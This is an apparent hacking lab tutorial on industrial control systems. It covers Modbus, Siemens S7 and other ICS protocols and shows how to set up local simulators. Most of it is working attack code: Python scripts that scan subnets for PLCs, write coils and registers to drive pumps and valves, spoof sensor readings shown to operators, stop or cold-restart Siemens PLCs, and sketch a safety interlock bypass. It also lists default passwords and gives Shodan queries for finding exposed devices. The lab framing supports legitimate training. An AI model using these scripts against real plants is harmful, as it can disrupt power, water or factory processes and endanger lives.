# SCADA/ICS Hacking — Industrial Control Systems — Lab

## Overview

ICS/SCADA controls power grids, water treatment, pipelines, factories, and nuclear plants. These systems run on protocols (Modbus, DNP3, S7Comm, BACnet, EtherNet/IP) designed 20-40 years ago for reliability — not security. Most have zero authentication. All labs against your **own simulated environments**.

---

## 1. Common ICS Protocols

| Protocol | Port | Transport | Authentication | Where Used |
|---|---|---|---|---|
| **Modbus** | 502/tcp | TCP or RTU (serial) | None | PLCs, RTUs, sensors, HMIs |
| **DNP3** | 20000/tcp | TCP or serial | Optional (rarely enabled) | Power grid, water, oil & gas |
| **S7Comm** | 102/tcp | TCP | Weak (none often) | Siemens S7 PLCs |
| **S7Comm-Plus** | 102/tcp | TCP | Encrypted (since ~2018) | Siemens S7-1200/1500 |
| **BACnet** | 47808/udp | UDP | None | HVAC, building automation |
| **EtherNet/IP** | 44818/tcp+udp | TCP/UDP | None | Factory automation (Rockwell/Allen-Bradley) |
| **PROFINET** | 34964/udp | UDP | None | Factory automation (Siemens S7) |
| **IEC 60870-5-104** | 2404/tcp | TCP | Optional | Power grid (especially Europe) |
| **MQTT** | 1883/tcp | TCP | Username/password (optional) | IoT, industrial sensors |

---

## 2. Setting Up an ICS Lab (Docker)

```bash
# Modbus TCP slave (device simulator)
docker run -d --name modbus-slave -p 5020:5020 \
  oitc/modbus-server

# Conpot — full ICS honeypot (multiple protocols)
docker run -d --name conpot -p 502:502 -p 102:102 -p 44818:44818 \
  -p 47808:47808/udp -p 20000:20000 -p 2404:2404 \
  honeynet/conpot

# OpenPLC Runtime — full PLC emulator with web interface
docker run -d --name openplc -p 8080:8080 -p 502:502 -p 20000:20000 \
  thiagoralves/openplc
# Web: http://localhost:8080  (login: openplc / openplc)
```

### Conpot configuration

```bash
# Conpot emulates real ICS devices and responds like a real PLC would
pip install conpot

# Run with Modbus template (simulated Siemens S7-200)
conpot -f --template default

# Listen on all interfaces
conpot -f --template default -i 0.0.0.0

# Check what it exposes:
nmap -sV -p 502,102,44818,47808 localhost
```

---

## 3. Modbus — The Most Common ICS Protocol

### Modbus Function Codes

```
0x01 - Read Coils (digital outputs, read/write, 1-bit)
0x02 - Read Discrete Inputs (digital inputs, read-only, 1-bit)
0x03 - Read Holding Registers (analog outputs, read/write, 16-bit)
0x04 - Read Input Registers (analog inputs, read-only, 16-bit)
0x05 - Write Single Coil
0x06 - Write Single Register
0x0F - Write Multiple Coils
0x10 - Write Multiple Registers

Common data at known addresses:
  Holding registers 0-10:   Temperature, pressure, flow rate setpoints
  Input registers 0-10:     Actual sensor readings
  Coils 0-10:               Pumps, valves, motors (ON/OFF)
  Discrete inputs 0-10:     Limit switches, alarm states
```

### Modbus scanning with pymodbus

```python
#!/usr/bin/env python3
"""modbus_scan.py — Read data from a Modbus TCP device"""
import sys
from pymodbus.client import ModbusTcpClient

target = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
port = int(sys.argv[2]) if len(sys.argv) > 2 else 502

client = ModbusTcpClient(target, port=port)
if not client.connect():
    print(f"[-] Could not connect to {target}:{port}")
    sys.exit(1)

print(f"[+] Connected to {target}:{port}")

# Read coils (digital outputs) — unit ID 1 is common default
coils = client.read_coils(0, 20, unit=1)
if not coils.isError():
    print(f"  Coils 0-19: {coils.bits[:20]}")

# Read discrete inputs
inputs = client.read_discrete_inputs(0, 20, unit=1)
if not inputs.isError():
    print(f"  Discrete Inputs 0-19: {inputs.bits[:20]}")

# Read holding registers (critical — these control the process)
regs = client.read_holding_registers(0, 30, unit=1)
if not regs.isError():
    print(f"  Holding Regs 0-29: {regs.registers[:30]}")

# Read input registers (sensor readings)
inputs = client.read_input_registers(0, 30, unit=1)
if not inputs.isError():
    print(f"  Input Regs 0-29: {inputs.registers[:30]}")

client.close()
```

### Modbus write operations

```python
#!/usr/bin/env python3
"""modbus_write.py — Write to Modbus registers/lcoils
DANGER: ONLY use against your own lab simulator, NEVER on real ICS"""
import sys
from pymodbus.client import ModbusTcpClient

target = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
client = ModbusTcpClient(target, port=502)

if client.connect():
    # Turn a coil ON (e.g., open a valve)
    result = client.write_coil(0, True, unit=1)
    print(f"Write coil 0 ON: {'OK' if not result.isError() else 'FAIL'}")

    # Write a holding register (e.g., change a temperature setpoint)
    result = client.write_register(10, 150, unit=1)
    print(f"Write register 10 = 150: {'OK' if not result.isError() else 'FAIL'}")

    # Write multiple registers at once (batch control)
    result = client.write_registers(20, [100, 200, 300, 400], unit=1)
    print(f"Write multiple registers: {'OK' if not result.isError() else 'FAIL'}")

    client.close()
```

### Network scan for Modbus devices

```bash
# Quick Python scan of a subnet
python3 << 'EOF'
from pymodbus.client import ModbusTcpClient
import ipaddress

subnet = ipaddress.ip_network("192.168.1.0/24")
for ip in subnet.hosts():
    ip_str = str(ip)
    try:
        c = ModbusTcpClient(ip_str, port=502, timeout=0.5)
        if c.connect():
            print(f"[+] Modbus: {ip_str}:502")
            c.close()
    except:
        pass
EOF
```

---

## 4. Nmap ICS Scripts

```bash
# Modbus device discovery + info
nmap -sV -p 502 --script modbus-discover 192.168.1.0/24

# Siemens S7 PLC enumeration
nmap -sV -p 102 --script s7-info 192.168.1.0/24

# BACnet device discovery
nmap -sV -p 47808 --script bacnet-info 192.168.1.0/24

# DNP3 enumeration
nmap -sV -p 20000 --script dnp3-info 192.168.1.0/24

# EtherNet/IP device discovery
nmap -sV -p 44818 --script enip-info 192.168.1.0/24

# IEC 104 enumeration
nmap -sV -p 2404 --script iec-identify 192.168.1.0/24

# All ICS protocols at once
nmap -sV -p 102,502,2404,9600,20000,34964,44818,47808 \
  --script "modbus-*,s7-*,bacnet-*,dnp3-*,enip-*,iec-*" \
  --script-timeout 10s 192.168.1.0/24
```

---

## 5. S7Comm — Siemens PLC Exploitation

Siemens S7 PLCs use the S7Comm protocol on TCP port 102. Older S7-300/400 and early S7-1200 have no authentication.

```bash
# Install python-snap7 (requires snap7 library)
# Ubuntu/Debian:
sudo apt install -y libsnap7-dev
pip install python-snap7

# Or download snap7 from: http://snap7.sourceforge.net/
```

### Connect and read/write PLC data

```python
#!/usr/bin/env python3
"""Siemens S7 PLC interaction — LAB USE ONLY"""
import snap7
from snap7.util import get_bool, set_bool, get_real, set_real

plc = snap7.client.Client()
plc.connect("192.168.1.100", 0, 1)  # IP, rack=0, slot=1

# Get PLC info
print(f"Connected: {plc.get_connected()}")
print(f"CPU state: {plc.get_cpu_state()}")

# Read Data Block 1 (DB1) — start at byte 0, read 100 bytes
data = plc.db_read(1, 0, 100)
print(f"DB1 first 20 bytes: {data[:20].hex()}")

# Parse values from DB (depends on PLC program layout)
# Example: first 4 bytes = float (temperature setpoint)
temp = get_real(data, 0)
print(f"Temperature setpoint: {temp}")

# Write to DB1 — MODIFYING VALUES IS EXTREMELY DANGEROUS
new_data = bytearray(data)
set_real(new_data, 0, 150.0)  # Set temperature to 150 degrees
# plc.db_write(1, 0, new_data)  # UNCOMMENT ONLY IN LAB

plc.disconnect()
plc.destroy()
```

### PLC control commands

```python
#!/usr/bin/env python3
"""PLC control — DANGEROUS, LAB ONLY"""
import snap7

plc = snap7.client.Client()
plc.connect("192.168.1.100", 0, 1)

# Read CPU status
state = plc.get_cpu_state()
print(f"Current state: {state}")

# STOP the PLC (all outputs freeze — industrial process halts)
# plc.plc_stop()

# COLD restart (clears all data blocks, reinitializes program)
# plc.plc_cold_start()

# HOT restart (resumes from last state, resets non-retentive memory)
# plc.plc_hot_start()

plc.disconnect()
plc.destroy()
```

### S7-1200/1500 with password protection

```bash
# Modern S7-1200/1500 (FW >= 4.0) use S7Comm-Plus with encryption
# Older firmware (FW < 4.0) have password checks but no encryption

# If password is set, reads/writes fail with authentication errors
# Common default passwords: "", "00000000", "11111111", "admin"

# Brute force via s7_password_hashes_extractor + hashcat
# Extracts password hash from communication (if you can sniff traffic)
```

---

## 6. ICS Attack Scenarios

### Scenario 1 — Read and spoof sensor readings

```python
#!/usr/bin/env python3
"""Read legitimate sensor values, then inject false readings"""
from pymodbus.client import ModbusTcpClient

client = ModbusTcpClient("192.168.1.100")
client.connect()

# Read real pressure sensor (assume it's at input register 5)
real = client.read_input_registers(5, 1, unit=1)
print(f"Real pressure: {real.registers[0]}")

# Write false pressure to a different register the HMI reads
# This makes the operator see false data
client.write_register(100, 999)

# Or directly overwrite the sensor register if writable
client.write_register(5, 0)
print("Sensor spoofed — HMI now shows false readings")
client.close()
```

### Scenario 2 — Control a pump/valve

```python
#!/usr/bin/env python3
from pymodbus.client import ModbusTcpClient

client = ModbusTcpClient("192.168.1.100")
client.connect()

# Read current state of all coils (outputs)
coils = client.read_coils(0, 30, unit=1)
print(f"Coils: {coils.bits}")

# Turn ON coil 5 (e.g., pump #1)
client.write_coil(5, True, unit=1)
print("Pump #1: ON")

# Read back to verify
result = client.read_coils(5, 1, unit=1)
print(f"Confirmation: coil 5 = {result.bits[0]}")

client.close()
```

### Scenario 3 — Safety interlock bypass

```python
#!/usr/bin/env python3
"""Read safety interlock status, then disable it"""
from pymodbus.client import ModbusTcpClient

client = ModbusTcpClient("192.168.1.100")
client.connect()

# Read safety interlock status (discrete input 20 = emergency stop)
estop = client.read_discrete_inputs(20, 1, unit=1)
print(f"E-Stop: {'ENGAGED' if estop.bits[0] else 'NORMAL'}")

# If safety interlock is exposed as a writeable coil:
# client.write_coil(20, False, unit=1)  # BYPASS E-STOP — NEVER DO THIS

# Read safety parameters
safety_regs = client.read_holding_registers(0x100, 10, unit=1)
print(f"Safety registers: {safety_regs.registers}")

# Many PLCs have safety-related registers at specific addresses
# e.g., Siemens F-systems use F-DBs (Fail-Safe Data Blocks)
client.close()
```

---

## 7. OpenPLC — Full PLC Simulator

OpenPLC is a fully functional PLC runtime. Upload ladder logic, ST (Structured Text), or LD (Ladder Diagram) programs.

```bash
# Access web interface: http://localhost:8080
# Default login: openplc / openplc

# After login, you can:
# 1. Upload a PLC program (ST, LD, or IL)
# 2. Start/Stop the PLC
# 3. Monitor variables in real-time
# 4. Communicate via Modbus on port 502

# From Python, connect to OpenPLC via Modbus:
python3 << 'EOF'
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient("localhost", port=502)
c.connect()
# OpenPLC exposes registers at %QW0 (holding reg 0-), %IW0 (input reg 0-), etc.
regs = c.read_holding_registers(1024, 10, unit=1)
print(f"OpenPLC QW registers: {regs.registers}")
inputs = c.read_input_registers(0, 10, unit=1)
print(f"OpenPLC IW registers: {inputs.registers}")
c.close()
EOF
```

---

## 8. Shodan for ICS Discovery

```bash
# Shodan queries for internet-exposed ICS devices
curl -s "https://api.shodan.io/shodan/host/search?key=YOUR_API_KEY&query=port:502" | jq '.matches[:5][] | "\(.ip_str):\(.port) \(.org)"'

# Common Shodan queries:
# port:502                    # Modbus
# port:102                    # Siemens S7
# port:47808                  # BACnet
# port:20000                  # DNP3
# port:44818                  # EtherNet/IP
# port:2404                   # IEC 104
# port:9600 response code     # Omron FINS
# "Schneider Electric"        # Vendor-specific

# Use Shodan CLI
pip install shodan
shodan init YOUR_API_KEY
shodan search "port:502 country:US" --fields ip_str,org
shodan search "port:102 S7" --fields ip_str,org
```

---

## 9. Full Lab Script

```bash
#!/bin/bash
# SCADA/ICS Hacking Lab — against your own simulators

echo "========================================="
echo "SCADA/ICS Hacking Lab"
echo "========================================="

# 1. Set up Modbus simulator
echo -e "\n[1] Setting up ICS simulators..."

# Try Docker first
if docker ps &>/dev/null; then
    echo "  Starting Conpot (multi-protocol ICS honeypot)..."
    docker rm -f conpot 2>/dev/null
    docker run -d --name conpot -p 502:502 -p 102:102 \
      -p 47808:47808/udp -p 20000:20000 -p 2404:2404 \
      honeynet/conpot 2>/dev/null && echo "  Conpot running" || echo "  Docker failed"
else
    echo "  Docker not available. Use Python instead:"
fi

# Install required Python packages
echo -e "\n[2] Installing tools..."
pip install pymodbus pyserial 2>/dev/null

# Wait for simulator
sleep 3

# 3. Scan for Modbus
echo -e "\n[3] Scanning for Modbus device on localhost:502..."
python3 -c "
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient('127.0.0.1', port=502, timeout=2)
if c.connect():
    print('  [+] Modbus device found on port 502')
    try:
        r = c.read_holding_registers(0, 10, unit=1)
        if not r.isError():
            print(f'  Registers 0-9: {r.registers[:10]}')
    except:
        pass
    c.close()
else:
    print('  [ ] No Modbus device. Start simulator:')
    print('      python3 -c \"from pymodbus.server import StartTcpServer; from pymodbus.datastore import ModbusSlaveContext, ModbusSequentialDataBlock; store = ModbusSlaveContext(hr=ModbusSequentialDataBlock(0, [100]*100)); StartTcpServer(context=store, address=(\"0.0.0.0\", 502))\"')
"

# 4. Nmap reference
echo -e "\n[4] Nmap ICS scripts:"
echo "  Modbus:      nmap -sV -p 502 --script modbus-discover TARGET"
echo "  Siemens S7:  nmap -sV -p 102 --script s7-info TARGET"
echo "  BACnet:      nmap -sV -p 47808 --script bacnet-info TARGET"
echo "  DNP3:        nmap -sV -p 20000 --script dnp3-info TARGET"
echo "  EtherNet/IP: nmap -sV -p 44818 --script enip-info TARGET"
echo "  All ICS:     nmap -sV -p 102,502,2404,20000,47808,44818 --script 'modbus-*,s7-*,bacnet-*,dnp3-*,enip-*' TARGET"

# 5. Write demonstration
echo -e "\n[5] Writing to Modbus (demo only, local sim):"
python3 -c "
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient('127.0.0.1', port=502, timeout=2)
if c.connect():
    c.write_coil(0, True, unit=1)
    c.write_register(10, 9999, unit=1)
    print('  Wrote coil 0=ON, register 10=9999')
    c.close()
" 2>/dev/null || echo "  No simulator to write to"

echo -e "\n[6] ICS Protocol Reference:"
echo "  502/tcp   — Modbus (most common PLC protocol, no auth)"
echo "  102/tcp   — Siemens S7Comm"
echo "  20000/tcp — DNP3 (power grid, water)"
echo "  47808/udp — BACnet (HVAC, building automation)"
echo "  44818/tcp — EtherNet/IP (Rockwell/Allen-Bradley)"
echo "  2404/tcp  — IEC 60870-5-104 (power grid in Europe)"

echo -e "\n[+] Lab complete."
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `pymodbus` | Modbus TCP/RTU client (Python) |
| `python-snap7` | Siemens S7 PLC client (Python) |
| `OpenPLC` | Full PLC runtime simulator (Modbus, DNP3, web IDE) |
| `Conpot` | Multi-protocol ICS honeypot (emulates real devices) |
| `Nmap` (ICS NSE scripts) | ICS protocol identification and enumeration |
| `Shodan` | Internet-wide ICS device discovery |
| `plcscan` | PLC vulnerability scanner |
| `Wireshark` | ICS protocol dissection (Modbus, S7Comm, DNP3 dissectors) |
| `GRFICS` | Full chemical plant simulation with 3D visualization |

---

## Defense & Security Notes

- **NEVER scan or write to real ICS devices** — can cause physical damage, production loss, injury, or death
- **ICS protocols have no authentication by default** — any device on the OT network can control everything
- **Air-gap is not security** — Stuxnet (2009) proved this by jumping air-gaps via USB; assume all OT is reachable
- **Purdue Model** for segmentation: Level 5 (Enterprise) → Level 3 (DMZ/Historian) → Level 1/0 (PLCs/sensors)
- **Data diodes** — one-way communication from OT to IT (read-only monitoring)
- **Change default passwords** — many PLCs ship with no password or "0000" / "00000000"
- **Firewall rules** — allow only engineering workstation IPs to reach PLCs on port 102/502
- **Network monitoring** — passive ICS protocol monitors (Nozomi, Dragos, Claroty) that don't inject traffic
- After this lab: understand the Stuxnet attack chain — Siemens S7 PLCs, manipulated centrifuge speed controllers, and the world's first cyber-physical weapon
